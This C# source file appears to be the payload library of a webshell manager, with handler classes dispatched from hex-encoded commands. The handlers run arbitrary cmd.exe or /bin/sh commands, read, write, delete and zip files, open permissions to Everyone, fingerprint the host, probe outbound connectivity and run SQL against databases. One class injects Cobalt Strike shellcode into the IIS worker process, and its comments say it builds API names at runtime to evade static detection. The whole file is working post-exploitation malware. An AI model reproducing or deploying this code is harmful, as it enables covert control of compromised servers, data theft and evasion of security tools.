using System;
using System.Collections.Generic;
using System.Data;
using System.Data.Common;
using System.Data.Odbc;
using System.Data.SqlClient;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;

public class Ae{
  string p; string w; Assembly asm;
  public Ae(string p,string w,Assembly asm){this.p=p;this.w=w;this.asm=asm;}
  static int U16(byte[] b,int o){return ((b[o]&255)<<8)|(b[o+1]&255);}
  static int U32(byte[] b,int o){return ((b[o]&255)<<24)|((b[o+1]&255)<<16)|((b[o+2]&255)<<8)|(b[o+3]&255);}
  static int HX(char c){return c<='9'?c-'0':((c|32)-'a'+10);}
  static byte[] HB(string s){int n=s.Length/2;byte[] b=new byte[n];for(int i=0;i<n;i++){b[i]=(byte)((HX(s[i*2])<<4)|HX(s[i*2+1]));}return b;}
  public string Run(){
    try{
      byte[] q=HB(p); byte[] b=new byte[q.Length-1]; Array.Copy(q,1,b,0,b.Length);
      int o=6; o+=32;
      int cl=U32(b,o); o+=4;
      if(cl>0)o+=cl;
      int n=U16(b,o); o+=2;
      string[] A=new string[n];
      for(int i=0;i<n;i++){int ln=U32(b,o);o+=4;A[i]=Encoding.UTF8.GetString(b,o,ln);o+=ln;}
      string op=A[0];
      string[] args=new string[Math.Max(0,A.Length-1)];
      Array.Copy(A,1,args,0,args.Length);
      Type t=asm.GetType(op);
      object inst=Activator.CreateInstance(t,new object[]{args});
      FieldInfo wf=t.GetField("W");
      if(wf!=null)wf.SetValue(inst,w);
      return (string)t.GetMethod("Run").Invoke(inst,null);
    }catch(Exception ex){return "ERR:"+ex;}
  }
}

public class AsCmd{
  public string W; string[] A;
  public AsCmd(string[] A){this.A=A;}
  public string Run(){
    string c=A[0]; bool win=A.Length>1&&A[1]=="1"; bool det=A.Length>2&&A[2]=="1";
    try{
      ProcessStartInfo si;
      if(win)si=new ProcessStartInfo("cmd.exe","/c \""+c+"\"");
      else si=new ProcessStartInfo("/bin/sh","-c \""+c.Replace("\\","\\\\").Replace("\"","\\\"")+"\"");
      si.UseShellExecute=false;si.RedirectStandardOutput=true;si.RedirectStandardError=true;si.RedirectStandardInput=true;si.CreateNoWindow=true;
      Process p=Process.Start(si);
      p.StandardInput.Close();
      if(det)return "";
      string eb="";
      System.Threading.Thread et=new System.Threading.Thread(delegate(){try{eb=p.StandardError.ReadToEnd();}catch{}});
      et.Start();
      string o=p.StandardOutput.ReadToEnd();
      p.WaitForExit();
      et.Join();
      return o+eb;
    }catch(Exception ex){return "ERR:"+ex;}
  }
}

public class AsProbe{
  public string W; string[] A;
  public AsProbe(string[] A){this.A=A;}
  public string Run(){
    try{
      return "ASPARTAME_TEST_OK|"+Environment.OSVersion.VersionString+"|"+Environment.MachineName+"|"+Environment.UserName+"|"+Environment.Version+"|"+Dns.GetHostAddresses(Environment.MachineName)[0]+"\n";
    }catch(Exception ex){return "ERR:"+ex;}
  }
}

public class AsList{
  public string W; string[] A;
  public AsList(string[] A){this.A=A;}
  public string Run(){
    StringBuilder sb=new StringBuilder();
    try{
      DirectoryInfo d=new DirectoryInfo(A[0]);
      FileSystemInfo[] fs=d.GetFileSystemInfos();
      foreach(FileSystemInfo f in fs){
        long size=4096; string type="directory";
        FileInfo fi=f as FileInfo;
        if(fi!=null){type="file";size=fi.Length;}
        long mtime=(long)(f.LastWriteTimeUtc-System.DateTime.Parse("1970-01-01T00:00:00Z")).TotalSeconds;
        sb.Append(f.Name+"|"+type+"|"+size+"|"+mtime+"|rwx|unknown|unknown\n");
      }
    }catch(Exception ex){sb.Append("ERROR|DIRECTORY_LIST_FAILED:"+A[0]+"\n");}
    return sb.ToString();
  }
}

public class AsStat{
  public string W; string[] A;
  public AsStat(string[] A){this.A=A;}
  public string Run(){
    try{
      bool isDir=Directory.Exists(A[0]);
      FileSystemInfo fsi=isDir?(FileSystemInfo)new DirectoryInfo(A[0]):new FileInfo(A[0]);
      long size=isDir?0:((FileInfo)fsi).Length;
      return "NAME="+fsi.Name+"\nPATH="+fsi.FullName+"\nSIZE="+size+"\nISDIR="+(isDir?"True":"False")+
        "\nATIME="+fsi.LastAccessTimeUtc.ToString("yyyy-MM-ddTHH:mm:ssZ")+
        "\nMTIME="+fsi.LastWriteTimeUtc.ToString("yyyy-MM-ddTHH:mm:ssZ")+
        "\nCTIME="+fsi.CreationTimeUtc.ToString("yyyy-MM-ddTHH:mm:ssZ")+
        "\nMODE=unknown\n";
    }catch(Exception ex){return "ERR:"+ex;}
  }
}

public class AsRead{
  public string W; string[] A;
  public AsRead(string[] A){this.A=A;}
  public string Run(){
    try{
      long off=A.Length>1?long.Parse(A[1]):0L;
      long len=A.Length>2?long.Parse(A[2]):0L;
      using(FileStream fs=new FileStream(A[0],FileMode.Open,FileAccess.Read,FileShare.ReadWrite)){
        if(len>0){
          if(off>fs.Length)off=fs.Length;
          long n=Math.Min(len,fs.Length-off);
          fs.Seek(off,SeekOrigin.Begin);
          byte[] buf=new byte[n];
          int read=0; while(read<n){int r=fs.Read(buf,read,(int)(n-read));if(r<=0)break;read+=r;}
          if(read==n)return Convert.ToBase64String(buf);
          byte[] cut=new byte[read];Array.Copy(buf,cut,read);
          return Convert.ToBase64String(cut);
        }
        byte[] all=new byte[fs.Length];
        int r2=0;while(r2<all.Length){int r=fs.Read(all,r2,all.Length-r2);if(r<=0)break;r2+=r;}
        return Convert.ToBase64String(all);
      }
    }catch(Exception ex){return "ERR:READ:"+ex;}
  }
}

public class AsTail{
  public string W; string[] A;
  public AsTail(string[] A){this.A=A;}
  public string Run(){
    try{
      long max=A.Length>1?long.Parse(A[1]):262144L;
      using(FileStream fs=new FileStream(A[0],FileMode.Open,FileAccess.Read,FileShare.ReadWrite)){
        long start=fs.Length>max?fs.Length-max:0;
        fs.Seek(start,SeekOrigin.Begin);
        byte[] buf=new byte[fs.Length-start];
        int read=0;while(read<buf.Length){int r=fs.Read(buf,read,buf.Length-read);if(r<=0)break;read+=r;}
        byte[] cut=new byte[read];Array.Copy(buf,cut,read);
        return Convert.ToBase64String(cut);
      }
    }catch(Exception ex){return "ERR:READ:"+ex;}
  }
}

public class AsWrite{
  public string W; string[] A;
  public AsWrite(string[] A){this.A=A;}
  public string Run(){
    try{
      byte[] data=Convert.FromBase64String(A[1]);
      string m=A.Length>2?A[2]:"t";
      if(m=="n"){
        if(File.Exists(A[0]))return "EXISTS";
        File.WriteAllBytes(A[0],data);
        return "OK:"+new FileInfo(A[0]).Length;
      }
      if(m=="a"){
        using(FileStream fs=new FileStream(A[0],FileMode.Append,FileAccess.Write,FileShare.Read))fs.Write(data,0,data.Length);
        return "OK:"+new FileInfo(A[0]).Length;
      }
      File.WriteAllBytes(A[0],data);
      return "OK:"+new FileInfo(A[0]).Length;
    }catch(Exception ex){return "ERR:"+ex;}
  }
}

public class AsExists{
  public string W; string[] A;
  public AsExists(string[] A){this.A=A;}
  public string Run(){
    if(File.Exists(A[0]))return "f\t0\t0";
    if(Directory.Exists(A[0]))return "d\t0\t0";
    return "-1";
  }
}

public class AsSize{
  public string W; string[] A;
  public AsSize(string[] A){this.A=A;}
  public string Run(){
    if(Directory.Exists(A[0]))return "d\t0\t0";
    try{return "f\t0\t"+new FileInfo(A[0]).Length;}catch(Exception){return "-1";}
  }
}

public class AsChmod{
  public string W; string[] A;
  public AsChmod(string[] A){this.A=A;}
  public string Run(){
    try{
      string m=A[1];string g=(m[0]=='7'||m[0]=='5')?"F":((m[0]=='6'||m[0]=='4')?"R":"N");
      ProcessStartInfo si=new ProcessStartInfo("cmd.exe","/c icacls \""+A[0].Replace("\\","\\\\")+"\" /grant Everyone:"+g);
      si.UseShellExecute=false;si.CreateNoWindow=true;
      Process p=Process.Start(si);p.WaitForExit();
      return "OK";
    }catch(Exception ex){return "FAIL: "+ex.Message;}
  }
}

public class AsRm{
  public string W; string[] A;
  public AsRm(string[] A){this.A=A;}
  public string Run(){
    try{
      bool dir=A.Length>1&&A[1]=="1";
      if(dir){if(Directory.Exists(A[0]))Directory.Delete(A[0],true);}
      else{if(File.Exists(A[0]))File.Delete(A[0]);}
      return (File.Exists(A[0])||Directory.Exists(A[0]))?"FAIL":"OK";
    }catch(Exception ex){return "ERR:"+ex;}
  }
}

public class AsMkdir{
  public string W; string[] A;
  public AsMkdir(string[] A){this.A=A;}
  public string Run(){
    try{
      Directory.CreateDirectory(A[0]);
      return Directory.Exists(A[0])?"OK":"FAIL";
    }catch(Exception ex){return "ERR:"+ex;}
  }
}

public class AsMove{
  public string W; string[] A;
  public AsMove(string[] A){this.A=A;}
  public string Run(){
    try{
      string src=A[0],dst=A[1];
      string parent=Path.GetDirectoryName(dst);
      if(!string.IsNullOrEmpty(parent))Directory.CreateDirectory(parent);
      if(Directory.Exists(src)){if(Directory.Exists(dst))Directory.Delete(dst,true);Directory.Move(src,dst);}
      else{if(File.Exists(dst))File.Delete(dst);File.Move(src,dst);}
      return "OK";
    }catch(Exception ex){return "ERR:"+ex;}
  }
}

public class AsCopy{
  public string W; string[] A;
  public AsCopy(string[] A){this.A=A;}
  public string Run(){
    try{Copy(A[0],A[1]);return "OK";}catch(Exception ex){return "ERR:"+ex;}
  }
  static void Copy(string src,string dst){
    string parent=Path.GetDirectoryName(dst);
    if(!string.IsNullOrEmpty(parent))Directory.CreateDirectory(parent);
    if(Directory.Exists(src)){
      Directory.CreateDirectory(dst);
      foreach(string d in Directory.GetDirectories(src))Copy(d,Path.Combine(dst,Path.GetFileName(d)));
      foreach(string f in Directory.GetFiles(src))File.Copy(f,Path.Combine(dst,Path.GetFileName(f)),true);
    }else File.Copy(src,dst,true);
  }
}

public class AsDrives{
  public string W; string[] A;
  public AsDrives(string[] A){this.A=A;}
  public string Run(){
    StringBuilder sb=new StringBuilder();
    try{
      foreach(DriveInfo d in DriveInfo.GetDrives())sb.Append(d.Name+"|directory|4096|0|rwx|unknown|unknown\n");
    }catch(Exception){}
    return sb.ToString();
  }
}

public class AsWs{
  public string W; string[] A;
  public AsWs(string[] A){this.A=A;}
  public string Run(){
    try{
      // W 的语义随壳而变：执行器壳可能传 aspx/ashx 文件路径，
      // 其余壳传壳所在目录（旧版 MAGIC/MAGIC_XOR 壳传站点根目录，客户端
      // Workspace 探测会用 Exists 验证并按 URL 目录段推导纠偏）。统一归一化
      // 到目录，否则文件管理器会把 .aspx 当目录，上传/列目录全部失败。
      if(!string.IsNullOrEmpty(W)){
        if(File.Exists(W)){
          string d=Path.GetDirectoryName(W);
          if(!string.IsNullOrEmpty(d))return "DIR:"+d+"\nDBG:";
        }else if(Directory.Exists(W)){
          return "DIR:"+W+"\nDBG:";
        }
      }
      return "DIR:"+Environment.CurrentDirectory+"\nDBG:";
    }catch(Exception ex){return "DIR:\nDBG:"+ex;}
  }
}

public class AsSys{
  public string W; string[] A;
  public AsSys(string[] A){this.A=A;}
  public string Run(){
    StringBuilder sb=new StringBuilder();
    sb.Append("===SYSINFO_START===\n");
    try{
      if(Environment.OSVersion.Platform==PlatformID.Win32NT){
        // Windows：与 JSP/PHP/ASP 口径一致，直接回显 systeminfo。
        try{
          ProcessStartInfo si=new ProcessStartInfo("cmd.exe","/c systeminfo");
          si.UseShellExecute=false;si.RedirectStandardOutput=true;si.RedirectStandardError=true;si.CreateNoWindow=true;
          using(Process p=Process.Start(si)){
            sb.Append(p.StandardOutput.ReadToEnd());
            p.WaitForExit();
            string se=p.StandardError.ReadToEnd();
            if(se.Length>0)sb.Append("[STDERR]").Append(se);
          }
        }catch(Exception de){sb.Append("ERR:").Append(de).Append('\n');}
      }else{
        sb.Append("OS Name: "+Environment.OSVersion.Platform+"\n");
        sb.Append("OS Version: "+Environment.OSVersion.VersionString+"\n");
        sb.Append("OS Arch: "+Environment.GetEnvironmentVariable("PROCESSOR_ARCHITECTURE")+"\n");
        sb.Append("Host Name: "+Environment.MachineName+"\n");
        sb.Append("User: "+Environment.UserDomainName+"\\"+Environment.UserName+"\n");
        sb.Append("CLR Version: "+Environment.Version+"\n");
        sb.Append("User Dir: "+Environment.CurrentDirectory+"\n");
      }
    }catch(Exception ex){sb.Append("ERR:").Append(ex).Append('\n');}
    sb.Append("===SYSINFO_END===\n");
    return sb.ToString();
  }
}

public class AsEgress{
  public string W; string[] A;
  public AsEgress(string[] A){this.A=A;}
  public string Run(){
    StringBuilder sb=new StringBuilder();
    sb.Append("===EGRESS_START===\n");
    sb.Append("C|dotnet-socket,dns\n");
    string[] pp=A.Length>0&&A[0].Length>0?A[0].Split(','):new string[0];
    foreach(string t in pp){
      bool ok=false;string m="",ip="",dt="";
      try{IPAddress[] addrs=Dns.GetHostAddresses(t);if(addrs.Length>0)ip=addrs[0].ToString();}catch(Exception){dt="DNS 失败";}
      int[] ports=new int[]{80,443};
      foreach(int port in ports){
        if(ok)break;
        try{using(TcpClient c=new TcpClient()){c.ReceiveTimeout=1500;c.SendTimeout=1500;IAsyncResult ar=c.BeginConnect(t,port,null,null);if(ar.AsyncWaitHandle.WaitOne(1500)&&c.Connected){ok=true;m="tcp"+port;}c.Close();}}catch(Exception){}
      }
      sb.Append("P|"+t+"|domain|"+(ok?"1":"0")+"|"+m+"|"+ip+"|"+dt+"\n");
    }
    string[] dd=A.Length>1&&A[1].Length>0?A[1].Split(','):new string[0];
    foreach(string d in dd){
      bool ok=false;string ip="",dt="";
      try{IPAddress[] addrs=Dns.GetHostAddresses(d);if(addrs.Length>0){ip=addrs[0].ToString();ok=true;}}catch(Exception){dt="解析失败";}
      sb.Append("D|"+d+"|domain|"+(ok?"1":"0")+"|dotnet-dns|"+ip+" "+dt+"\n");
    }
    sb.Append("===EGRESS_END===\n");
    return sb.ToString();
  }
}

public class AsZip{
  public string W; string[] A;
  public AsZip(string[] A){this.A=A;}
  static uint[] CT;
  static AsZip(){
    CT=new uint[256];
    for(uint i=0;i<256;i++){uint c=i;for(int k=0;k<8;k++)c=((c&1)!=0)?(0xEDB88320u^(c>>1)):(c>>1);CT[i]=c;}
  }
  static uint Crc(byte[] b){uint c=0xFFFFFFFFu;foreach(byte x in b)c=CT[(c^x)&0xFF]^(c>>8);return c^0xFFFFFFFFu;}
  static void W16(Stream s,int v){s.WriteByte((byte)(v&255));s.WriteByte((byte)((v>>8)&255));}
  static void W32(Stream s,uint v){s.WriteByte((byte)(v&255));s.WriteByte((byte)((v>>8)&255));s.WriteByte((byte)((v>>16)&255));s.WriteByte((byte)((v>>24)&255));}
  public string Run(){
    try{
      string src=A[0],dst=A[1];
      string parent=Path.GetDirectoryName(dst);
      if(!string.IsNullOrEmpty(parent))Directory.CreateDirectory(parent);
      List<string> names=new List<string>();
      List<byte[]> datas=new List<byte[]>();
      if(Directory.Exists(src)){
        string root=src.TrimEnd('\\','/');
        Collect(src,root,names,datas);
      }else if(File.Exists(src)){
        names.Add(Path.GetFileName(src));
        datas.Add(File.ReadAllBytes(src));
      }else return "ERR:not found";
      using(FileStream fs=new FileStream(dst,FileMode.Create,FileAccess.Write)){
        List<int> offs=new List<int>();
        for(int i=0;i<names.Count;i++){
          offs.Add((int)fs.Position);
          byte[] nb=Encoding.UTF8.GetBytes(names[i]);
          byte[] d=datas[i];
          uint crc=Crc(d);
          W32(fs,0x04034b50);W16(fs,20);W16(fs,0x0800);W16(fs,0);W16(fs,0);W16(fs,0);
          W32(fs,crc);W32(fs,(uint)d.Length);W32(fs,(uint)d.Length);
          W16(fs,nb.Length);W16(fs,0);fs.Write(nb,0,nb.Length);fs.Write(d,0,d.Length);
        }
        int cdStart=(int)fs.Position;
        for(int i=0;i<names.Count;i++){
          byte[] nb=Encoding.UTF8.GetBytes(names[i]);
          byte[] d=datas[i];
          uint crc=Crc(d);
          W32(fs,0x02014b50);W16(fs,20);W16(fs,20);W16(fs,0x0800);W16(fs,0);W16(fs,0);W16(fs,0);
          W32(fs,crc);W32(fs,(uint)d.Length);W32(fs,(uint)d.Length);
          W16(fs,nb.Length);W16(fs,0);W16(fs,0);W16(fs,0);W16(fs,0);W32(fs,0);W32(fs,(uint)offs[i]);
          fs.Write(nb,0,nb.Length);
        }
        int cdSize=(int)fs.Position-cdStart;
        W32(fs,0x06054b50);W16(fs,0);W16(fs,0);W16(fs,names.Count);W16(fs,names.Count);
        W32(fs,(uint)cdSize);W32(fs,(uint)cdStart);W16(fs,0);
      }
      return "OK";
    }catch(Exception ex){return "ERR:"+ex;}
  }
  static void Collect(string dir,string root,List<string> names,List<byte[]> datas){
    string rel=dir.Substring(root.Length).Replace('\\','/').TrimStart('/');
    if(rel.Length>0){names.Add(rel+"/");datas.Add(new byte[0]);}
    foreach(string d in Directory.GetDirectories(dir))Collect(d,root,names,datas);
    foreach(string f in Directory.GetFiles(dir)){
      string r=f.Substring(root.Length).Replace('\\','/').TrimStart('/');
      names.Add(r);datas.Add(File.ReadAllBytes(f));
    }
  }
}

public class AsDb{
  public string W; string[] A;
  public AsDb(string[] A){this.A=A;}
  static string Esc(string s){
    if(s==null)return "";
    StringBuilder b=new StringBuilder();
    foreach(char c in s){
      if(c=='"')b.Append("\\\"");
      else if(c=='\\')b.Append("\\\\");
      else if(c=='\n')b.Append("\\n");
      else if(c=='\r')b.Append("\\r");
      else if(c=='\t')b.Append("\\t");
      else if(c<32)b.Append("\\u"+((int)c).ToString("x4"));
      else b.Append(c);
    }
    return b.ToString();
  }
  public string Run(){
    string AS_A=A[7],AS_TYPE=A[0],AS_HOST=A[1],AS_DB=A[3],AS_USER=A[4],AS_PASS=A[5],AS_SQL=A[8];
    int AS_PORT=int.Parse(A[2]);bool AS_SID=A[6]=="1";int AS_MAX=int.Parse(A[9]);
    string AS_OUT="";DbConnection AS_C=null;string AS_DRIVER="";
    try{
      if(AS_TYPE=="mysql"){
        try{Type AS_T=Type.GetType("MySql.Data.MySqlClient.MySqlConnection, MySql.Data");if(AS_T!=null){var AS_B=new DbConnectionStringBuilder();AS_B["Server"]=AS_HOST;AS_B["Port"]=AS_PORT;AS_B["Database"]=AS_DB;AS_B["User ID"]=AS_USER;AS_B["Password"]=AS_PASS;var AS_TMP=(DbConnection)Activator.CreateInstance(AS_T,new object[]{AS_B.ConnectionString});AS_TMP.Open();AS_C=AS_TMP;AS_DRIVER="MySql.Data";}}catch{AS_C=null;}
        if(AS_C==null){try{Type AS_T=Type.GetType("MySqlConnector.MySqlConnection, MySqlConnector");if(AS_T!=null){var AS_B=new DbConnectionStringBuilder();AS_B["Server"]=AS_HOST;AS_B["Port"]=AS_PORT;AS_B["Database"]=AS_DB;AS_B["User ID"]=AS_USER;AS_B["Password"]=AS_PASS;var AS_TMP=(DbConnection)Activator.CreateInstance(AS_T,new object[]{AS_B.ConnectionString});AS_TMP.Open();AS_C=AS_TMP;AS_DRIVER="MySqlConnector";}}catch{AS_C=null;}}
        if(AS_C==null){
          string[] AS_DS=new string[]{"MySQL ODBC 8.0 Unicode Driver","MySQL ODBC 8.0 ANSI Driver","MySQL ODBC 5.3 Unicode Driver","MariaDB ODBC 3.1 Driver"};
          foreach(string AS_D in AS_DS){try{var AS_B=new OdbcConnectionStringBuilder();AS_B["Driver"]=AS_D;AS_B["Server"]=AS_HOST;AS_B["Port"]=AS_PORT;AS_B["Database"]=AS_DB;AS_B["Uid"]=AS_USER;AS_B["Pwd"]=AS_PASS;var AS_TMP=new OdbcConnection(AS_B.ConnectionString);AS_TMP.Open();AS_C=AS_TMP;AS_DRIVER="ODBC("+AS_D+")";break;}catch{AS_C=null;}}
        }
      }else if(AS_TYPE=="sqlserver"){
        var AS_B=new SqlConnectionStringBuilder();
        AS_B.DataSource=AS_HOST+","+AS_PORT;
        if(AS_DB!="")AS_B.InitialCatalog=AS_DB;
        AS_B.UserID=AS_USER;AS_B.Password=AS_PASS;AS_B.ConnectTimeout=10;AS_B["Encrypt"]=false;
        AS_C=new SqlConnection(AS_B.ConnectionString);AS_DRIVER="System.Data.SqlClient";AS_C.Open();
      }else if(AS_TYPE=="postgresql"){
        string[] AS_DS=new string[]{"PostgreSQL Unicode","PostgreSQL ANSI"};
        foreach(string AS_D in AS_DS){try{var AS_B=new OdbcConnectionStringBuilder();AS_B["Driver"]=AS_D;AS_B["Server"]=AS_HOST;AS_B["Port"]=AS_PORT;AS_B["Database"]=(AS_DB=="")?"postgres":AS_DB;AS_B["Uid"]=AS_USER;AS_B["Pwd"]=AS_PASS;var AS_TMP=new OdbcConnection(AS_B.ConnectionString);AS_TMP.Open();AS_C=AS_TMP;AS_DRIVER="ODBC("+AS_D+")";break;}catch{AS_C=null;}}
      }else if(AS_TYPE=="oracle"){
        Type AS_T=Type.GetType("Oracle.ManagedDataAccess.Client.OracleConnection, Oracle.ManagedDataAccess");
        if(AS_T==null)AS_T=Type.GetType("System.Data.OracleClient.OracleConnection, System.Data.OracleClient");
        if(AS_T!=null){var AS_B=new DbConnectionStringBuilder();AS_B["User ID"]=AS_USER;AS_B["Password"]=AS_PASS;AS_B["Data Source"]=AS_SID?(AS_HOST+":"+AS_PORT+":"+AS_DB):(AS_HOST+":"+AS_PORT+"/"+AS_DB);var AS_TMP=(DbConnection)Activator.CreateInstance(AS_T,new object[]{AS_B.ConnectionString});AS_TMP.Open();AS_C=AS_TMP;AS_DRIVER="OracleClient";}
      }else if(AS_TYPE=="sqlite"){
        if(AS_DB=="")throw new Exception("SQLite 需要填写目标机文件路径");
        try{Type AS_T=Type.GetType("System.Data.SQLite.SQLiteConnection, System.Data.SQLite");if(AS_T!=null){var AS_B=new DbConnectionStringBuilder();AS_B["Data Source"]=AS_DB;var AS_TMP=(DbConnection)Activator.CreateInstance(AS_T,new object[]{AS_B.ConnectionString});AS_TMP.Open();AS_C=AS_TMP;AS_DRIVER="System.Data.SQLite";}}catch{AS_C=null;}
        if(AS_C==null){try{var AS_B=new OdbcConnectionStringBuilder();AS_B["Driver"]="SQLite3 ODBC Driver";AS_B["Database"]=AS_DB;var AS_TMP=new OdbcConnection(AS_B.ConnectionString);AS_TMP.Open();AS_C=AS_TMP;AS_DRIVER="ODBC(SQLite3)";}catch{AS_C=null;}}
      }else{
        throw new Exception("不支持的数据库类型: "+AS_TYPE);
      }
      if(AS_C==null)throw new Exception("目标 .NET 没有可用的数据库驱动（MySQL: MySql.Data/MySqlConnector/ODBC；PostgreSQL: ODBC；Oracle: ManagedDataAccess；SQLite: System.Data.SQLite/ODBC）");
      if(AS_C.State!=ConnectionState.Open)AS_C.Open();
      if(AS_A=="test"){
        string AS_VER="";
        try{using(var AS_CMD=AS_C.CreateCommand()){AS_CMD.CommandText=AS_SQL;using(var AS_RD=AS_CMD.ExecuteReader()){if(AS_RD.Read()&&!AS_RD.IsDBNull(0))AS_VER=Convert.ToString(AS_RD.GetValue(0),CultureInfo.InvariantCulture);}}}catch{}
        AS_OUT="{\"success\":true,\"message\":\"连接成功\",\"driver\":\""+Esc(AS_DRIVER)+"\",\"version\":\""+Esc(AS_VER)+"\"}";
      }else if(AS_A=="exec"){
        int AS_UC=0;
        using(var AS_CMD=AS_C.CreateCommand()){AS_CMD.CommandText=AS_SQL;AS_UC=AS_CMD.ExecuteNonQuery();}
        AS_OUT="{\"success\":true,\"isResultSet\":false,\"updateCount\":"+AS_UC+"}";
      }else{
        using(var AS_CMD=AS_C.CreateCommand()){
          AS_CMD.CommandText=AS_SQL;
          using(var AS_RD=AS_CMD.ExecuteReader()){
            int AS_N=AS_RD.FieldCount;
            if(AS_N<=0){AS_OUT="{\"success\":true,\"isResultSet\":false,\"updateCount\":"+AS_RD.RecordsAffected+"}";}
            else{
              var AS_SB=new StringBuilder("{\"success\":true,\"isResultSet\":true,\"columns\":[");
              for(int AS_I=0;AS_I<AS_N;AS_I++){if(AS_I>0)AS_SB.Append(',');AS_SB.Append('"').Append(Esc(AS_RD.GetName(AS_I))).Append('"');}
              AS_SB.Append("],\"rows\":[");
              int AS_CNT=0;bool AS_TR=false;
              while(AS_RD.Read()){
                if(AS_MAX>0&&AS_CNT>=AS_MAX){AS_TR=true;break;}
                if(AS_CNT>0)AS_SB.Append(',');
                AS_SB.Append('[');
                for(int AS_I=0;AS_I<AS_N;AS_I++){
                  if(AS_I>0)AS_SB.Append(',');
                  if(AS_RD.IsDBNull(AS_I)){AS_SB.Append("null");}
                  else{
                    object AS_V=AS_RD.GetValue(AS_I);
                    string AS_S=(AS_V is byte[])?BitConverter.ToString((byte[])AS_V).Replace("-",""):Convert.ToString(AS_V,CultureInfo.InvariantCulture);
                    if(AS_S==null)AS_S="";
                    if(AS_S.Length>2000)AS_S=AS_S.Substring(0,2000)+"...";
                    AS_SB.Append('"').Append(Esc(AS_S)).Append('"');
                  }
                }
                AS_SB.Append(']');
                AS_CNT++;
              }
              AS_SB.Append("],\"rowCount\":").Append(AS_CNT);
              if(AS_TR)AS_SB.Append(",\"truncated\":true");
              AS_SB.Append('}');
              AS_OUT=AS_SB.ToString();
            }
          }
        }
      }
    }catch(Exception AS_E){
      AS_OUT="{\"success\":false,\"message\":\""+Esc(AS_E.Message)+"\"}";
    }finally{
      if(AS_C!=null){try{AS_C.Dispose();}catch{}}
    }
    return "ASPARTAME_DB_BEGIN"+Convert.ToBase64String(Encoding.UTF8.GetBytes(AS_OUT))+"ASPARTAME_DB_END";
  }
}

// AsRunSC：CS Shellcode 进程内加载（不拉起任何子进程，本进程 w3wp 直接执行）。
// A[0]=临时 .bin 路径（读后删除），A[1]=mode：pool=RW→RX+ThreadPool 委托调用，
// thread=RWX+CreateThread 并立即返回。敏感 API 名由字符数组运行时拼出，
// 减少静态字符串特征；仅保留 GetModuleHandle/GetProcAddress 两个引导声明。
public class AsRunSC{
  public string W; string[] A;
  public AsRunSC(string[] A){this.A=A;}
  [DllImport("kernel32.dll",SetLastError=true)] static extern IntPtr GetModuleHandle(string n);
  [DllImport("kernel32.dll",SetLastError=true)] static extern IntPtr GetProcAddress(IntPtr h,string n);
  [DllImport("kernel32.dll",SetLastError=true)] static extern IntPtr LoadLibrary(string n);
  delegate IntPtr vaD(IntPtr a,UIntPtr s,uint t,uint p);
  delegate bool vpD(IntPtr a,UIntPtr s,uint n,out uint o);
  delegate IntPtr ctD(IntPtr a,UIntPtr s,IntPtr f,IntPtr q,uint c,out uint i);
  delegate bool chD(IntPtr h);
  delegate void dgD();
  static string S(params char[] c){return new string(c);}
  static IntPtr Mod(){
    string n=S('k','e','r','n','e','l','3','2','.','d','l','l');
    IntPtr h=GetModuleHandle(n);
    if(h==IntPtr.Zero)h=LoadLibrary(n);
    return h;
  }
  static object Fn(IntPtr h,string n,Type t){
    IntPtr p=GetProcAddress(h,n);
    if(p==IntPtr.Zero)throw new Exception("noapi");
    return Marshal.GetDelegateForFunctionPointer(p,t);
  }
  public string Run(){
    try{
      string path=A[0];
      string mode=A.Length>1?A[1]:"pool";
      byte[] b=File.ReadAllBytes(path);
      try{File.Delete(path);}catch{}
      if(b.Length==0)return "ERR:empty";
      IntPtr k=Mod();
      if(k==IntPtr.Zero)return "ERR:nomodule";
      vaD va=(vaD)Fn(k,S('V','i','r','t','u','a','l','A','l','l','o','c'),typeof(vaD));
      if(mode=="thread"){
        IntPtr p=va(IntPtr.Zero,new UIntPtr((uint)b.Length),0x3000,0x40);
        if(p==IntPtr.Zero)return "ERR:VirtualAlloc";
        Marshal.Copy(b,0,p,b.Length);
        ctD ct=(ctD)Fn(k,S('C','r','e','a','t','e','T','h','r','e','a','d'),typeof(ctD));
        chD ch=(chD)Fn(k,S('C','l','o','s','e','H','a','n','d','l','e'),typeof(chD));
        uint tid;
        IntPtr h=ct(IntPtr.Zero,UIntPtr.Zero,p,IntPtr.Zero,0,out tid);
        if(h==IntPtr.Zero)return "ERR:CreateThread";
        ch(h);
        return "OK";
      }
      IntPtr q=va(IntPtr.Zero,new UIntPtr((uint)b.Length),0x3000,0x04);
      if(q==IntPtr.Zero)return "ERR:VirtualAlloc";
      Marshal.Copy(b,0,q,b.Length);
      vpD vp=(vpD)Fn(k,S('V','i','r','t','u','a','l','P','r','o','t','e','c','t'),typeof(vpD));
      uint oldp;
      if(!vp(q,new UIntPtr((uint)b.Length),0x20,out oldp))return "ERR:VirtualProtect";
      dgD dg=(dgD)Marshal.GetDelegateForFunctionPointer(q,typeof(dgD));
      System.Threading.ThreadPool.QueueUserWorkItem(delegate(object o){try{dg();}catch{}});
      return "OK";
    }catch(Exception ex){return "ERR:"+ex.Message;}
  }
}
